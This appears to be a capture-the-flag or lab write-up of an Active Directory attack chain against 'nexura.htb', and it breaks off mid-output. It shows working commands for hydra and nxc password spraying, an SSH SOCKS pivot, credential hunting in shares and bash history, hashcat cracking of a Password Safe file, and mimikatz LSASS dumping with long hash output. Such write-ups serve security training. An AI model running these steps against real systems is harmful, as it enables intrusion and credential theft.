## Skills Assessment

### Initial Reconnaissance

1. nse and version scan on `DMZ01`.

```
sudo nmap -sCV -T5 $target_ip
```

output:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 71:08:b0:c4:f3:ca:97:57:64:97:70:f9:fe:c5:0c:7b (RSA)
|   256 45:c3:b5:14:63:99:3d:9e:b3:22:51:e5:97:76:e1:50 (ECDSA)
|_  256 2e:c2:41:66:46:ef:b6:81:95:d5:aa:35:23:94:55:38 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### Username Crafting

2. clone [username-anarchy](https://github.com/urbanadventurer/username-anarchy.git).

```
git clone https://github.com/urbanadventurer/username-anarchy.git && cd username-anarchy
```

3. put "Betty Jayde" into a file.

```
echo "Betty Jayde" > ../name.txt
```

4. craft common username conventions with "Betty Jayde".

```
./username-anarchy -i ../name.txt > usernames.txt
```

### Password Spraying

5. password spray with hydra with the list of usernames.

```
hydra -L usernames.txt -p 'Texas123!@#' ssh://$target_ip
```

output:
```
[22][ssh] host: 10.129.234.116   login: jbetty   password: Texas123!@#
```

initial credentials found.

username: `jbetty`
password: `Texas123!@#`

### Setting up SSH SOCKS tunnel

6. ssh to `DMZ01`, this opens a SOCKS listener on `127.0.0.1:9050`.

```
ssh -D 9050 jbetty@$target_ip
```

output:
```
jbetty@DMZ01:~$ 
```

leave this terminal running, open another terminal. check tunnel status with `ss -tlnp | grep 9050`

7. point proxychains config to `socks4 127.0.0.1 9050`.

```
sudo tail -n1 /etc/proxychains4.conf
```

output:
```
socks4  127.0.0.1 9050
```

note: this is kali's default config.

### DMZ01 Domain Hunting

8. enumerate `/etc/hosts` to look for the domain.

```
jbetty@DMZ01:~$ cat /etc/hosts
```

output:
```
127.0.0.1 localhost
127.0.1.1 ubuntu
172.16.119.11 nexura.htb DC01 DC01.nexura.htb
# The following lines are desirable for IPv6 capable hosts
::1     ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

`nexura.htb` is the ad domain.

### DMZ01 Credential Hunting

9. try looking for ssh keys.

```
jbetty@DMZ01:~$ grep -rnw "PRIVATE KEY" /home/* 2>/dev/null

jbetty@DMZ01:~$ grep -rnw "ssh-rsa" /home/* 2>/dev/null
```

no output.

10. try looking for scheduled job creds.

```
jbetty@DMZ01:~$ cat /etc/crontab ; ls -la /etc/cron.*/
```

nothing useful here.

11. inspect bash history for creds.

```
jbetty@DMZ01:~$ tail -n5 /home/*/.bash*
```

found something.

```
sshpass -p "dealer-screwed-gym1" ssh hwilliam@file01
```

username: `hwilliam`
password: `dealer-screwed-gym1`

### Enumeration of Internal Subnet Authorization

12. try to rdp to `FILE01`.

```
proxychains xfreerdp /v:172.16.119.10 /u:hwilliam /p:'dealer-screwed-gym1'
```

output:
```
[15:48:20:963] [7772:00001e5f] [ERROR][com.freerdp.core.nla] - [nla_recv_pdu]: Early User Auth active: FAILURE authorization result 0x00000005
[15:48:20:963] [7772:00001e5f] [ERROR][com.freerdp.core] - [nla_recv_pdu]: ERRCONNECT_ACCESS_DENIED [0x00020016]
```

authenticated but not authorized.

13. try to rdp to `DC01`.

```
proxychains xfreerdp /v:172.16.119.11 /u:hwilliam /p:'dealer-screwed-gym1'
```

output:
```
[15:48:40:196] [7932:00001eff] [ERROR][com.freerdp.core.nla] - [nla_recv_pdu]: Early User Auth active: FAILURE authorization result 0x00000005
[15:48:40:196] [7932:00001eff] [ERROR][com.freerdp.core] - [nla_recv_pdu]: ERRCONNECT_ACCESS_DENIED [0x00020016]
```

14. try to rdp to `JUMP01`.

```
proxychains xfreerdp /v:172.16.119.7 /u:hwilliam /p:'dealer-screwed-gym1'
```

output:
<p align="center">
  <img src="screenshots/jump01-rdp.png" alt="jump01-rdp.png" width="1000">
</p>

15. recent files of `JUMP01`; also tells us that the network share of `FILE01` is accessible.

output:
<p align="center">
  <img src="screenshots/jump01-recent-files.png" alt="jump01-recent-files.png" width="1000">
</p>

### Credential Hunting in Network Shares

16. list `FILE01`'s shares.

```
PS C:\Users\hwilliam> net view \\file01
```

output:
```
Shared resources at \\file01



Share name  Type  Used as  Comment

-------------------------------------------------------------------------------
HR          Disk
IT          Disk  (UNC)
MANAGEMENT  Disk  (UNC)
PRIVATE     Disk  (UNC)
TRANSFER    Disk
The command completed successfully.
```

17. search inside `\\file01\hr\`.

```
PS C:\Users\hwilliam> Get-ChildItem -Path \\file01\hr\ -Recurse -File -Include *password* -ErrorAction SilentlyContinue | Select-Object FullName
```

output:
```
FullName
--------
\\file01\hr\2024\Password Policy 2024.doc
\\file01\hr\2025\Password Policy 2025.doc
\\file01\hr\Archive\Employee-Passwords_OLD.plk
\\file01\hr\Archive\Employee-Passwords_OLD.psafe3
\\file01\hr\Archive\Employee-Passwords_OLD_011.ibak
\\file01\hr\Archive\Employee-Passwords_OLD_012.ibak
\\file01\hr\Archive\Employee-Passwords_OLD_013.ibak
\\file01\hr\Archive\Password Policy OUTDATED.doc
```

a password safe 3 database, just need to crack the master password: `\\file01\hr\Archive\Employee-Passwords_OLD.psafe3`.

18. search inside `\\file01\it\`.

```
PS C:\Users\hwilliam> Get-ChildItem -Path \\file01\it\ -Recurse -File -Include *password* -ErrorAction SilentlyContinue | Select-Object FullName
```

no output.

19. search inside `\\file01\management\`.

```
PS C:\Users\hwilliam> Get-ChildItem -Path \\file01\management\ -Recurse -File -Include *password* -ErrorAction SilentlyContinue | Select-Object FullName
```

no output.

20. search inside `\\file01\private\`.

```
PS C:\Users\hwilliam> Get-ChildItem -Path \\file01\private\ -Recurse -File -Include *password* -ErrorAction SilentlyContinue | Select-Object FullName
```

output:
```
FullName
--------
\\file01\private\hwilliam\Online passwords.xlsx
```

`hwilliam`'s own saved logins, might be protected but can be cracked.

21. search inside `\\file01\transfer\`.

```
PS C:\Users\hwilliam> Get-ChildItem -Path \\file01\transfer\ -Recurse -File -Include *password* -ErrorAction SilentlyContinue | Select-Object FullName
```

no output.

### File exfiltration through the pivot

22. pull both files to kali.

```
proxychains smbclient //172.16.119.10/private -U 'nexura\hwilliam%dealer-screwed-gym1' -c 'cd hwilliam; get "Online passwords.xlsx"'

proxychains smbclient //172.16.119.10/hr -U 'nexura\hwilliam%dealer-screwed-gym1' -c 'cd Archive; get "Employee-Passwords_OLD.psafe3"'
```

output:
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.10:445  ...  OK
getting file \hwilliam\Online passwords.xlsx of size 7360 as Online passwords.xlsx (18.1 KiloBytes/sec) (average 18.1 KiloBytes/sec)

[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.10:445  ...  OK
getting file \Archive\Employee-Passwords_OLD.psafe3 of size 1080 as Employee-Passwords_OLD.psafe3 (4.8 KiloBytes/sec) (average 4.8 KiloBytes/sec)
```

### psafe3 Password Cracking

23. read `Online passwords.xlsx`.

<p align="center">
  <img src="screenshots/online-passwords-xlsx.png" alt="online-passwords-xlsx.png" width="1000">
</p>

nothing useful here.

24. hashcat takes the psafe3 file directly and crack it with mode `5200`.

```
hashcat -m 5200 Employee-Passwords_OLD.psafe3 /usr/share/wordlists/rockyou.txt
```

output:
```
Employee-Passwords_OLD.psafe3:michaeljackson                                       
                                                                                                                                                                      
Session..........: hashcat                                                         
Status...........: Cracked                                                         
Hash.Mode........: 5200 (Password Safe v3)                                         
Hash.Target......: Employee-Passwords_OLD.psafe3                                   
Time.Started.....: Fri Dec 18 16:33:51 2026 (4 mins, 23 secs)                      
Time.Estimated...: Fri Dec 18 16:38:14 2026 (0 secs)                               
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)                       
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)                         
Guess.Queue......: 1/1 (100.00%)                                                   
Speed.#01........:       40 H/s (95.96ms) @ Accel:480 Loops:1024 Thr:1 Vec:8       
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new                          
Progress.........: 10560/14344392 (0.07%)                                          
Rejected.........: 0/10560 (0.00%)                                                 
Restore.Point....: 9600/14344392 (0.07%), Iterations:262144                        
Restore.Sub......: #01:0/261120
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: juandiego -> sugarpie

Started: Fri Dec 18 16:33:43 2026
Stopped: Fri Dec 18 16:38:14 2026
```

password safe 3 master password: `michaeljackson`

25. list the passwords.

<p align="center">
  <img src="screenshots/master-password-entry.png" alt="master-password-entry.png" width="1000">
</p>

<p align="center">
  <img src="screenshots/bettyjayde-psafe3.png" alt="bettyjayde-psafe3.png" width="1000">
</p>

psafe3 creds:

`jbetty:xiao-nicer-wheels5`

`bdavid:caramel-cigars-reply1`

`stom:fails-nibble-disturb4`

`hwilliam:warned-wobble-occur8`

### netexec Password Spraying

26. line the credentials up, matched.

```
cat psafe3/usernames.txt && echo "---" && cat psafe3/passwords.txt
```

output:
```
jbetty
bdavid
stom
hwilliam
---
xiao-nicer-wheels5
caramel-cigars-reply1
fails-nibble-disturb4
warned-wobble-occur8
```

27. run a paired credential password spray on `JUMP01`'s rdp to discover valid credentials.

```
proxychains nxc rdp 172.16.119.7 -u psafe3/usernames.txt -p psafe3/passwords.txt --no-bruteforce --continue-on-success
```

`--no-bruteforce` - pair `usernames.txt` and `passwords.txt` positionally. nxc default is cartesian spray.

`--continue-on-success` - do not stop if valid credentials are found. this tests every account.

output:
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
RDP         172.16.119.7    3389   JUMP01           [*] Windows 10 or Windows Server 2016 Build 17763 (name:JUMP01) (domain:nexura.htb) (nla:True)
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
RDP         172.16.119.7    3389   JUMP01           [-] nexura.htb\jbetty:xiao-nicer-wheels5 (STATUS_LOGON_FAILURE)
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
RDP         172.16.119.7    3389   JUMP01           [+] nexura.htb\bdavid:caramel-cigars-reply1 (Pwn3d!)
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
RDP         172.16.119.7    3389   JUMP01           [-] nexura.htb\stom:fails-nibble-disturb4 (STATUS_LOGON_FAILURE)
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.7:3389  ...  OK
RDP         172.16.119.7    3389   JUMP01           [-] nexura.htb\hwilliam:warned-wobble-occur8 (STATUS_LOGON_FAILURE)
```

found new `JUMP01` credentials; admin because of "(Pwn3d!)".

username: `bdavid`
password: `caramel-cigars-reply1`

### mimikatz LSASS dumping

28. connect to `JUMP01` rdp using `bdavid`'s credentials, share mimikatz.

```
proxychains xfreerdp /v:172.16.119.7 /u:bdavid /p:'caramel-cigars-reply1' /drive:CompData,/usr/share/windows-resources/mimikatz
```

note: type `mimikatz` to find mimikatz directory.

output:
<p align="center">
  <img src="screenshots/share-mimikatz.png" alt="share-mimikatz.png" width="1000">
</p>

29. transfer `mimikatz.exe` to `JUMP01`.

```
PS C:\Users\bdavid\Desktop> copy \\tsclient\CompData\x64\mimikatz.exe C:\Users\bdavid\Desktop\
```

30. run mimikatz as administrator.

```
PS C:\Users\bdavid\Desktop> .\mimikatz.exe
```

output:
```
mimikatz # 
```

31. enable debug privilege.

```
mimikatz # privilege::debug
```

output:
```
Privilege '20' OK
```

32. attempt to extract lsass.

```
sekurlsa::logonpasswords
```

output:
```
Authentication Id : 0 ; 5266758 (00000000:00505d46)
Session           : RemoteInteractive from 5
User Name         : bdavid
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 4:34:15 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1105
        msv :
         [00000003] Primary
         * Username : bdavid
         * Domain   : NEXURA
         * NTLM     : 82c5ef7f2612567964070d04fe46a5d0
         * SHA1     : 71a8aa8444011bd599841eb1760ae0240e5451e1
         * DPAPI    : f72c50843831ce99704c8c3ce013dfe3
        tspkg :
        wdigest :
         * Username : bdavid
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : bdavid
         * Domain   : NEXURA.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 5257829 (00000000:00503a65)
Session           : Interactive from 5
User Name         : DWM-5
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 4:34:15 PM
SID               : S-1-5-90-0-5
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 2564624 (00000000:00272210)
Session           : RemoteInteractive from 3
User Name         : hwilliam
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 2:42:55 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1107
        msv :
         [00000003] Primary
         * Username : hwilliam
         * Domain   : NEXURA
         * NTLM     : f3ac86b290a51fb59a1a66f50b658e1f
         * SHA1     : 0f0bb9f660fcada8a11e033f4acaba020b7b946e
         * DPAPI    : 366e78bda1c8c5aad1fe56200a261b54
        tspkg :
        wdigest :
         * Username : hwilliam
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : hwilliam
         * Domain   : NEXURA.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 2556383 (00000000:002701df)
Session           : Interactive from 3
User Name         : DWM-3
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 2:42:54 PM
SID               : S-1-5-90-0-3
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 340166 (00000000:000530c6)
Session           : RemoteInteractive from 2
User Name         : stom
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 1:01:09 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1106
        msv :
         [00000003] Primary
         * Username : stom
         * Domain   : NEXURA
         * NTLM     : 21ea958524cfd9a7791737f8d2f764fa
         * SHA1     : f2fc2263e4d7cff0fbb19ef485891774f0ad6031
         * DPAPI    : 06e85cb199e902a0145ff04963e7dd72
        tspkg :
        wdigest :
         * Username : stom
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : stom
         * Domain   : NEXURA.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 321286 (00000000:0004e706)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 1:01:08 PM
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : 7bef0ee0b472d2c5805921324525f321
         * SHA1     : 6158a1877c4157ed624eb5c4d717e237525bbef1
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 33 3f 47 87 88 ef 02 f9 db 68 be 04 ae 0c 7a 44 7a 3e 65 34 e6 e0 12 cc 1e dc 04 49 7e c6 60 14 63 0d bc aa 97 21 d6 a6 21 7b 00 03 28 90 d9 8d 52 dc 22 2a 4b bc 66 1f d5 b7 1f fc f3 83 a1 af 87 07 24 76 9b 22 80 0f 0f 03 a4 02 a9 b5 37 9c 24 16 6f 63 ac 32 b9 33 81 1e 57 e0 29 92 10 67 d8 1b cc 65 81 b7 ed 92 4d 66 bd 4c d6 37 1a 8b 55 ab d5 71 97 9c d5 00 b2 3c b8 3d 76 d5 e2 42 41 e9 53 87 2e e6 9b f0 17 2f 57 e8 58 58 d1 f4 66 26 50 1e 6f ac 76 ef 4c f7 1e 16 35 c2 81 24 a5 f6 ac 2f 70 2a 68 e1 78 36 ab 52 d7 0d 47 f3 d4 dc 30 08 c6 fc 76 46 c0 08 12 8f 66 bd 3b 6e 71 79 33 30 20 39 84 5f ee c4 67 7a dd 12 b6 ed ad d9 35 ea 40 6d 05 1e 0e 49 f1 8c 83 e9 60 0b 24 d6 8c 7d e3 03 99 35 7c 10 91 8b 7b 3c 47 56
        ssp :
        credman :

Authentication Id : 0 ; 320693 (00000000:0004e4b5)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 1:01:08 PM
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 319163 (00000000:0004debb)
Session           : Interactive from 2
User Name         : UMFD-2
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 12/18/2026 1:01:08 PM
SID               : S-1-5-96-0-2
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : JUMP01$
Domain            : NEXURA
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-20
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : jump01$
         * Domain   : NEXURA.HTB
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 39939 (00000000:00009c03)
Session           : Interactive from 1
User Name         : UMFD-1
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-96-0-1
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 5266815 (00000000:00505d7f)
Session           : RemoteInteractive from 5
User Name         : bdavid
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 4:34:15 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1105
        msv :
         [00000003] Primary
         * Username : bdavid
         * Domain   : NEXURA
         * NTLM     : 82c5ef7f2612567964070d04fe46a5d0
         * SHA1     : 71a8aa8444011bd599841eb1760ae0240e5451e1
         * DPAPI    : f72c50843831ce99704c8c3ce013dfe3
        tspkg :
        wdigest :
         * Username : bdavid
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : bdavid
         * Domain   : NEXURA.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 5258352 (00000000:00503c70)
Session           : Interactive from 5
User Name         : DWM-5
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 4:34:15 PM
SID               : S-1-5-90-0-5
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 5257057 (00000000:00503761)
Session           : Interactive from 5
User Name         : UMFD-5
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 12/18/2026 4:34:15 PM
SID               : S-1-5-96-0-5
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
